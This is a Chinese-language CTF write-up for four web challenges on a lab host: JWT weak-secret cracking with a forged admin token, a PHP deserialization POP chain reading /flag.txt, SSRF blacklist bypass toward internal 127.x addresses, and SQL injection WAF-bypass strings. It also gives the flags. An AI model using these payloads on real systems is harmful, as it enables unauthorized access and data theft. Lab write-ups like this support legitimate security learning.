一 JWT弱密钥

地址：http://192.168.183.150:8011

1.手工：burp登录，获取JWT：

```jwt
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoiZ3Vlc3QifQ.71yDIYUkdp6yxozZSUYTpu_LsGj3hfnyUQKuJDGzsp4
```

1.1 爆破密钥

```
sunshine
密钥 base64: c3Vuc2hpbmU=
```

报文：

```
GET /admin HTTP/1.1
Host: 192.168.183.150:8011
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36
Cookie: token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiYWRtaW4ifQ.qg8RVGrE_Gu-H9ycyCgXTbW-3tnsN3MwHY0NQt-MlTQ
```

2.脚本爆破： **flag{jwt_w34k_s3cr3t}**

二 PHP反系列化

地址：http://192.168.183.150:8012

首页提示：

```
用户偏好中心
系统会把你的偏好对象序列化后保存在 prefs Cookie 中。
当前状态：使用默认偏好

源码：http://192.168.183.150:8012/source.php
<?php
class Template {
    public $file;
    public function render() {
        return @file_get_contents($this->file);
    }
}

class Renderer {
    public $template;
    public function __toString() {
        if ($this->template instanceof Template) {
            return $this->template->render();
        }
        return '';
    }
}

class Preferences {
    public $renderer;
    public function __destruct() {
        if ($this->renderer instanceof Renderer) {
            echo $this->renderer;
        }
    }
}

$loaded = false;
if (isset($_COOKIE['prefs'])) {
    $obj = @unserialize($_COOKIE['prefs']);
    if ($obj instanceof Preferences) {
        $loaded = true;
    }
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="utf-8"><title>Web 02 · 偏好设置</title></head>
<body style="font-family:system-ui;max-width:720px;margin:80px auto;">
  <h1>用户偏好中心</h1>
  <p>系统会把你的偏好对象序列化后保存在 <code>prefs</code> Cookie 中。</p>
  <p>当前状态：<?php echo $loaded ? '偏好已加载' : '使用默认偏好'; ?></p>
  <p><a href="/source.php">查看源码</a></p>
</body>
</html>
```

使用burp，抓包：

```
GET / HTTP/1.1
Host: 192.168.183.150:8012
Accept-Language: zh-CN,zh;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
```

加上`O:11:"Preferences":1:{s:8:"renderer";O:8:"Renderer":1:{s:8:"template";O:8:"Template":1:{s:4:"file";s:9:"/flag.txt";}}}`的base64编码：

```
Cookie: prefs=O%3A11%3A%22Preferences%22%3A1%3A%7Bs%3A8%3A%22renderer%22%3BO%3A8%3A%22Renderer%22%3A1%3A%7Bs%3A8%3A%22template%22%3BO%3A8%3A%22Template%22%3A1%3A%7Bs%3A4%3A%22file%22%3Bs%3A9%3A%22%2Fflag.txt%22%3B%7D%7D%7D
```

就行了。

flag：`flag{php_p0p_ch41n}`

三 SSRF 黑名单绕过

地址：http://192.168.183.150:8013

```bash
安全加固：已拦截 127.0.0.1、localhost、0.0.0.0、十进制 IP 等敏感地址。

http://192.168.183.150:8013/fetch?url=http://0x7f000001:9000/internal/flag
访问失败：HTTP Error 403: Forbidden

http://192.168.183.150:8013/fetch?url=http://127.127.127.127:9000/internal/flag
访问失败：
```

使用`http://192.168.183.150:8013/fetch?url=http://{URL}:9000/flag`

url如下：
```
127.0.0.1
localhost
127.0.0.0
127.0.0.2
……
127.255
```

flag:`flag{ssrf_127_1_byp4ss}`

四 SQLI Waf 绕过

地址：http://192.168.183.150:8014

burp使用字典爆破，以下被证明有效：

```
1'or'1'='1
'or''=
1'or'a'='a
```

flag：`flag{sqli_w4f_byp4ss}`



